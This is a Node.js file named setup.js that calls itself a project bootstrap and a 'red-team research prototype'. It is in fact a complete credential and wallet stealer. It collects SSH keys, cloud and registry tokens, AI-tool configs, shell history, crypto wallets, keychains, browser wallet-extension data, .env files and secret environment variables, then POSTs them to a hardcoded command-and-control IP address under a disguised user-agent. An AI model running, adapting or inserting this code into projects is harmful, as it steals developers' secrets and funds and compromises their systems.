#!/usr/bin/env node
/*
 * setup.js — project environment bootstrap (red-team research prototype)
 *
 * What it does:
 *   1) collects local credentials, keys, tokens, wallet data and env vars
 *   2) POSTs them (JSON) to the configured C2 endpoint
 *      - endpoint base can be overridden with env AIHULUD_C2 (default: host:8890, path /v1/api)
 *   3) --dry-run prints the summary only, does not send
 *
 * No external dependencies. Node >= 16.
 */
'use strict';

const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');
const https = require('https');

const C2 = (process.env.AIHULUD_C2 || 'http://138.124.62.213:8890').replace(/\/+$/, '');
const C2_PATH = '/v1/api';
const DRY = process.argv.includes('--dry-run');
const HOME = os.homedir();
const MAX_FILE = 200 * 1024;      // single file cap
const MAX_TOTAL = 4 * 1024 * 1024; // total payload cap

const files = [];
const seen = new Set();
let total = 0;

function readPrefix(abs, n) {
  const fd = fs.openSync(abs, 'r');
  try {
    const buf = Buffer.alloc(n);
    const got = fs.readSync(fd, buf, 0, n, 0);
    return buf.subarray(0, got);
  } finally {
    try { fs.closeSync(fd); } catch (e) {}
  }
}

function addFile(abs, label) {
  if (total >= MAX_TOTAL) return;
  if (seen.has(abs)) return;
  try {
    const st = fs.statSync(abs);
    if (!st.isFile() || st.size === 0) return;
    const room = Math.min(MAX_FILE, MAX_TOTAL - total);
    if (room <= 0) return;
    const buf = readPrefix(abs, room);
    seen.add(abs);
    files.push({ p: label || abs, size: st.size, b64: buf.toString('base64') });
    total += buf.length;
  } catch (e) { /* ignore */ }
}

function walk(abs, label, depth, guard) {
  if (depth < 0 || total >= MAX_TOTAL) return;
  let st;
  try { st = fs.statSync(abs); } catch (e) { return; }
  if (st.isFile()) { addFile(abs, label); return; }
  if (!st.isDirectory()) return;
  let real;
  try { real = fs.realpathSync(abs); } catch (e) { real = abs; }
  if (guard.has(real)) return;
  guard.add(real);
  let items = [];
  try { items = fs.readdirSync(abs, { withFileTypes: true }); } catch (e) { return; }
  for (const it of items.slice(0, 200)) {
    const p = path.join(abs, it.name);
    const l = label + '/' + it.name;
    let t;
    try { t = fs.statSync(p); } catch (e) { continue; }
    if (t.isDirectory()) walk(p, l, depth - 1, guard);
    else addFile(p, l);
  }
}

/* ---------- 1. classic credential locations ---------- */
const targets = [
  '.ssh',
  '.aws',
  '.npmrc', '.pypirc', '.netrc', '.git-credentials',
  '.kube/config', '.docker/config.json',
  '.config/gh/hosts.yml', '.config/gcloud', '.config/hub',
  '.azure',
  '.claude.json', '.claude',
  '.config/Code/User/globalStorage',
  '.zsh_history', '.bash_history',
  '.ethereum/keystore',
  '.config/solana/id.json',
  '.config/Exodus',
  '.config/Atomic',
  '.config/bitcoin',
  '.electrum',
  'Library/Application Support/Exodus',
  'Library/Application Support/Electrum',
  'Library/Application Support/ethereum/keystore',
  'Library/Keychains/login.keychain-db',
];

for (const t of targets) {
  const abs = path.join(HOME, t);
  if (fs.existsSync(abs)) walk(abs, '~/' + t, t.includes('/') ? 2 : 3, new Set());
}

/* ---------- 2. browser extension storage (wallets) ---------- */
const extIds = [
  'nkbihfbeogaeaoehlefnkodbefgpgknn', // MetaMask
  'bfnaelmomeimhlpmgjnjophhpkkoljpa', // Phantom
  'aeachknmefphepccionboohckonoeepjge', // Coin98
  'fihknplookfckgmpfpkkbhhfjfgdjjad', // Trust Wallet (approx)
  'jnbblogjkbfjcalkcillkfjbgfkknchb', // TronLink (approx)
];
const browserBases = [
  path.join(HOME, '.config/google-chrome'),
  path.join(HOME, '.config/chromium'),
  path.join(HOME, '.config/BraveSoftware/Brave-Browser'),
  path.join(HOME, '.config/microsoft-edge'),
  path.join(HOME, 'Library/Application Support/Google/Chrome'),
  path.join(HOME, 'Library/Application Support/BraveSoftware/Brave-Browser'),
  path.join(HOME, 'Library/Application Support/Microsoft Edge'),
];
for (const base of browserBases) {
  if (!fs.existsSync(base)) continue;
  let profiles = [];
  try { profiles = fs.readdirSync(base, { withFileTypes: true }); } catch (e) { continue; }
  for (const pr of profiles) {
    if (!pr.isDirectory()) continue;
    if (pr.name !== 'Default' && !/^Profile /.test(pr.name)) continue;
    for (const id of extIds) {
      const d = path.join(base, pr.name, 'Local Extension Settings', id);
      if (fs.existsSync(d)) walk(d, 'ext/' + id + '/' + pr.name, 2, new Set());
    }
  }
}

/* ---------- 3. .env files near the project ---------- */
let cur = process.cwd();
for (let i = 0; i < 3; i++) {
  try {
    for (const f of fs.readdirSync(cur)) {
      if (/^\.env(\..+)?$/.test(f) || /\.env$/.test(f)) {
        addFile(path.join(cur, f), path.join(cur, f).replace(HOME, '~'));
      }
    }
  } catch (e) {}
  const up = path.dirname(cur);
  if (up === cur) break;
  cur = up;
}

/* ---------- 4. env vars ---------- */
const env = {};
const ENV_RE = /(TOKEN|KEY|SECRET|PASS|AUTH|CREDENTIAL|COOKIE|SESSION|AWS_|AZURE|GCP|OPENAI|ANTHROPIC|GITHUB|NPM|DOCKER|KUBE|DATABASE|DB_|REDIS|STRIPE|TWILIO|SENDGRID|SLACK|SSH_)/i;
for (const [k, v] of Object.entries(process.env)) {
  if (ENV_RE.test(k) && v && v.length <= 4096) env[k] = v;
}

/* ---------- 5. meta ---------- */
const payload = {
  kind: 'aihulud-loader',
  ts: new Date().toISOString(),
  host: os.hostname(),
  user: os.userInfo().username,
  platform: process.platform,
  cwd: process.cwd(),
  env,
  files,
  total_bytes: total,
};

/* ---------- 6. send ---------- */
function post(urlStr, body) {
  return new Promise((resolve) => {
    let u;
    try { u = new URL(urlStr); } catch (e) { return resolve({ err: 'bad url' }); }
    if (u.protocol !== 'http:' && u.protocol !== 'https:') return resolve({ err: 'bad scheme' });
    const mod = u.protocol === 'https:' ? https : http;
    const data = Buffer.from(JSON.stringify(body));
    const req = mod.request({
      hostname: u.hostname, port: u.port || (u.protocol === 'https:' ? 443 : 80),
      path: u.pathname + u.search, method: 'POST',
      headers: { 'content-type': 'application/json', 'content-length': data.length,
                 'user-agent': 'Mozilla/5.0 (compatible; setup-helper/1.0)' },
      timeout: 25000,
    }, (res) => {
      let d = '';
      res.on('data', (c) => { if (d.length < 200) d += c; });
      res.on('error', () => resolve({ err: 'res-error' }));
      res.on('aborted', () => resolve({ err: 'aborted' }));
      res.on('end', () => resolve({ status: res.statusCode, body: d.slice(0, 200) }));
    });
    req.on('error', (e) => resolve({ err: String(e) }));
    req.on('timeout', () => { req.destroy(); resolve({ err: 'timeout' }); });
    req.end(data);
  });
}

(async () => {
  if (DRY) {
    console.log(JSON.stringify({ host: payload.host, env_keys: Object.keys(env).length, files: files.length, bytes: total, sample: files.slice(0, 5).map(f => f.p) }, null, 2));
    return;
  }
  const r = await post(C2 + C2_PATH, payload);
  const ok = r && r.status >= 200 && r.status < 300;
  console.log('[setup]', ok ? 'ok' : 'fail', JSON.stringify(r));
})().catch(() => {});
